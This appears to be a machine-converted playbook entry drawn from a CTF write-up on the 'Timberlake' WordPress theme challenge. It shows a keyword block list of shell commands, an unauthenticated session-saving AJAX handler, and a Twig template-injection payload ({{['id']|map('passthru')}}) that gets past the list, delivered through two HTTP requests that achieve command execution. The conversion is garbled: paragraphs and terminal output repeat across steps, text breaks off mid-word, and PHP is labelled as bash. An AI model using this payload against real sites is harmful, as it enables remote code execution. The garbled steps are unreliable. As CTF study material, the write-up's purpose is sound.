---
id: challenge-timberlake-47777b
name: Timberlake
description: 22 solves / 559 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆
category: misc
triggers: [timberlake, general, unknown]
tools: [file, docker]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: siunam321-ctf-writeups-649892256ffc
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Timberlake

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-649892256ffc.json` (`TECH-6563E4F6199D20E3`)
**Source validation:** `imported`

## When to use

- Timberlake
- general
- Unknown

## Steps

### 1. Enumeration

Index page: Huh, pretty cool theme. Let's find out the vulnerability in this challenge! In this challenge, we can download a file: In this theme, timberlake-theme, the home page template in timberlake-theme/index.php uses class Timber and PHP template engine Twig to render a template file from timberlake-theme/templates/template-home.twig: However, class Timber is not defined in this theme. After a quick searching for the class name, we can know that this theme is depended on a plugin called Tim

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Timberlake)-[2024.09.22|14:04:49(HKT)] └> file attachment.zip attachment.zip: Zip archive data, at least v2.0 to extract, compression method=store ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Timberlake)-[2024.09.22|14:04:52(HKT)] └> unzip attachment.zip Archive: attachment.zip creating: timberlake-theme/ inflating: timberlake-theme/style.css inflating: timberlake-theme/index.php inflating: timberlake-theme/functions.php crea

### 2. Enumeration (command 2)

Index page: Huh, pretty cool theme. Let's find out the vulnerability in this challenge! In this challenge, we can download a file: In this theme, timberlake-theme, the home page template in timberlake-theme/index.php uses class Timber and PHP template engine Twig to render a template file from timberlake-theme/templates/template-home.twig: However, class Timber is not defined in this theme. After a quick searching for the class name, we can know that this theme is depended on a plugin called Tim

```bash
function is_valid_template($content) {
    $pattern = '/\b(filter|system|cat|bash|bin|exec|_self|env|dump|app|sort|tac|file_excerpt|\/bin|FILENAME)\b/i';
    if (preg_match($pattern, $content)) {
        return false;
    } else {
        return true;
    }
}

function validate($filename) {
    $fullPath = Timber::$dirname[0] . '/' . $filename;
    // Thanks to a report from Patchstack Researcher Darius Sveikauskas we are now validating both the file names and the content.
    if ([...]) {
        if([...]) {
            if(is_valid_template(file_get_contents($fullPath)) === true) {
                return 1;             
            }
        }
    }
    return 0;
}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Timberlake)-[2024.09.22|14:04:49(HKT)] └> file attachment.zip attachment.zip: Zip archive data, at least v2.0 to extract, compression method=store ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Timberlake)-[2024.09.22|14:04:52(HKT)] └> unzip attachment.zip Archive: attachment.zip creating: timberlake-theme/ inflating: timberlake-theme/style.css inflating: timberlake-theme/index.php inflating: timberlake-theme/functions.php crea

### 3. Enumeration (command 3)

Index page: Huh, pretty cool theme. Let's find out the vulnerability in this challenge! In this challenge, we can download a file: In this theme, timberlake-theme, the home page template in timberlake-theme/index.php uses class Timber and PHP template engine Twig to render a template file from timberlake-theme/templates/template-home.twig: However, class Timber is not defined in this theme. After a quick searching for the class name, we can know that this theme is depended on a plugin called Tim

```bash
function save_session() {
    start_session();
    if (isset($_REQUEST['session_data'])) {
        $_SESSION['session_data'] = stripslashes($_REQUEST['session_data']);
        wp_send_json_success('Data is saved to session.');
    } else {
        wp_send_json_error('Some error happened.');
    }
}
add_action('wp_ajax_save_session', 'save_session');
add_action('wp_ajax_nopriv_save_session', 'save_session');
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Timberlake)-[2024.09.22|14:04:49(HKT)] └> file attachment.zip attachment.zip: Zip archive data, at least v2.0 to extract, compression method=store ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Timberlake)-[2024.09.22|14:04:52(HKT)] └> unzip attachment.zip Archive: attachment.zip creating: timberlake-theme/ inflating: timberlake-theme/style.css inflating: timberlake-theme/index.php inflating: timberlake-theme/functions.php crea

### 4. Exploitation

In order to pass all the checks in function validate, we need to fulfill the following requirements: 1. The template filename must not be the blacklisted file extension. (This check is completely useless) 2. The template file's content must include the Twig template string literal, such as {{.*?}} 3. The template file's content must not include the blacklisted keywords According to PayloadsAllTheThings, we can use function map and passthru to execute OS commands, as they're not included in the k Documented artifact: GET /wp-admin/admin-ajax.php?action=save_session&session_data={{['id']|map('passthru')}} HTTP/1.1 Host: localhost

**Expected:** {{['id']|map('passthru')}}

### 5. Exploitation (command 2)

In order to pass all the checks in function validate, we need to fulfill the following requirements: 1. The template filename must not be the blacklisted file extension. (This check is completely useless) 2. The template file's content must include the Twig template string literal, such as {{.*?}} 3. The template file's content must not include the blacklisted keywords According to PayloadsAllTheThings, we can use function map and passthru to execute OS commands, as they're not included in the k Documented artifact: GET /?page=sess_f5pel0q0csj7mu403bvl6c9rrk HTTP/1.1 Host: localhost

**Expected:** {{['id']|map('passthru')}}

## Placeholders to review

`FILENAME`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
